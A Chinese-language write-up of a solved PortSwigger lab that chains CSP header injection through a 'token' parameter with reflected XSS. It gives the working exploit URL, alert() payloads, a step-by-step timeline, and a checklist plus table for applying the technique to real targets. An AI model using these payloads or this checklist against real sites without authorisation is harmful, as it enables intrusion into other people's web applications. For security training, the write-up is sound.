# Mystery Lab 01：CSP 头注入绕过（Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger Web Security Academy · Mystery challenge |
| 实例 | `0a4b00f30451aeda820051fa001300b6.web-security-academy.net` |
| 目标 | 让浏览器执行 `alert()` |
| 结果 | **Solved** |
| 总耗时 | 约 40 分钟，约 60 个请求 |

## 一、最终利用链

```
https://<lab>/?token=%3Bscript-src-elem%20%27unsafe-inline%27
            &search=%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

三个条件同时成立才通：

| # | 条件 | 证据 |
|---|---|---|
| 1 | `token` 参数被拼进 CSP 响应头 | 请求 `/?token=PROBE` → `Content-Security-Policy: ... report-uri /csp-report?token=PROBE` |
| 2 | 注入的 `script-src-elem` 覆盖 `script-src` | CSP3 规范：`script-src-elem` 对 `<script>` 元素优先于 `script-src`；重复的 `script-src` 则被忽略 |
| 3 | `search` 参数零转义反射进 `<h1>` | 响应体含 `<h1>0 search results for '<script>alert(1)</script>'</h1>` |

注入后实际响应头：

```
default-src 'self'; object-src 'none'; script-src 'self'; style-src 'self';
report-uri /csp-report?token=;script-src-elem 'unsafe-inline'
```

## 二、时间线（含失败）

| 步骤 | 动作 | 结果 |
|---|---|---|
| 1 | 反射测试：`?search=<script>alert(1)</script>` | 服务端零转义 → **误判为已可利用** |
| 2 | 用户浏览器打开 | 无弹窗，未 Solved |
| 3 | 读响应头 | 发现 `script-src 'self'`，无 `unsafe-inline` |
| 4 | 路径爆破 30 条 | 仅 `/analytics`、`/csp-report`（空响应） |
| 5 | 测评论表单三字段 | `comment` 转义，`name`/`website` 未转义 |
| 6 | `website=javascript:alert(1)` | 表单客户端校验拦；HTTP 直提 → 服务端 400 |
| 7 | 检查 `report-uri` 的 `token=` 为空 | 怀疑该值动态生成 |
| 8 | `/?token=PROBE` | **反射进 CSP 头** |
| 9 | 注入 `;script-src-elem 'unsafe-inline'` | 头生效 |
| 10 | 组合 token + search | 弹窗 + Solved |

## 三、三条弯路与根因

### 弯路 1：先发 payload，后读策略

**现象**：第 1 步就宣布"找到反射型 XSS"，第 2 步被现实打回。

**根因**：把"服务端不转义"等同于"可利用"。CSP 是浏览器层约束，**HTTP 响应体里完全看不到**，必须读响应头。

**规则**：任何 XSS 测试的第一步是 `curl -I` 读 CSP；没有 CSP 才轮到 payload。

### 弯路 2：应用面小于 10 个端点时做 30 条路径爆破

**现象**：第 4 步发了 30 个请求，只多发现两个空响应端点。

**根因**：没有先做"应用面清点"。首页只有 5 个文章链接 + 1 个搜索表单 + 1 个评论表单，总面积极小，爆破的信息增益接近零。

**规则**：先提取 HTML 里所有 `href`/`action`/`src`，得到完整端点清单；清单少于 20 条时，爆破没有意义。

### 弯路 3：逐字段测试而非一次性覆盖

**现象**：先测 `comment`（转义，浪费两轮），后才发现 `name`/`website` 未转义。

**根因**：假设"同一表单转义策略一致"。实际是逐字段实现的——正文转义、`website` 做 URL 校验、`name` 完全不校验。

**规则**：拿到表单，一次性对**每个字段**各发一个探测载荷，再逐个看渲染位置，不要串行试探。

## 四、这次怎么才找到突破点

关键线索是**响应头里那个空参数**：

```
report-uri /csp-report?token=
```

它暗示"token 由服务端动态拼装"。空值意味着当前请求没带这个参数——于是有了"如果我带上会怎样"的假设，一击命中。

**通用启发**：CSP、`Location`、`Link`、`Refresh`、`Content-Disposition` 这些**响应头里出现的动态片段**，都是可注入面。它们不出现在 HTML 里，常规 XSS 扫描器不会看。

## 五、沉淀：CSP 优先的检查流程

```
① 读响应头
   curl -I → Content-Security-Policy / X-Frame-Options / report-to
② 拆解策略
   列出每个 fetch 指令：script-src / default-src / script-src-elem / style-src
   确认是否有 'unsafe-inline'、nonce、hash
③ 找覆盖点
   重复指令 → 第一个生效
   更细粒度指令 → 优先（script-src-elem > script-src；style-src-attr > style-src）
   CSP3 独有指令（script-src-attr/elem）常常被漏配
④ 找注入面
   页面参数是否进入响应头？（report-uri / Location / Link / Refresh）
   响应头参数是否拼进策略文本？
⑤ 才轮到 payload
```

## 六、可迁移到真实目标的判断

| 现场 | 该做什么 |
|---|---|
| 目标有 CSP 但允许 `'unsafe-inline'` | 直接内联 payload 即可 |
| CSP 有 nonce/hash | 找能复用 nonce 的注入点（DOM clobbering、`<base>`） |
| CSP 无 nonce，`script-src 'self'` | 找同源可控 JS（上传、JSONP、反射进 `.js`）或**响应头注入** |
| 响应头出现 `?token=`、`?id=` 等空参数 | 立刻测参数污染，这是最容易被忽略的入口 |

## 七、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | `?token=PROBE` 反射进 CSP 头 | `GET /?token=PROBE` → 响应头 |
| E2 | 注入后头内容 | `GET /?token=%3Bscript-src-elem%20%27unsafe-inline%27` |
| E3 | 搜索零转义 | 响应体 `<h1>...'<script>alert(1)</script>'</h1>` |
| E4 | 评论正文转义 | `&lt;img src=1 onerror=alert(1)&gt;` |
| E5 | website 服务端校验 | `POST /post/comment` + `website=javascript:alert(1)` → 400 |
| E6 | 最终 Solved | 浏览器弹窗 + 实验页 Solved 标记 |
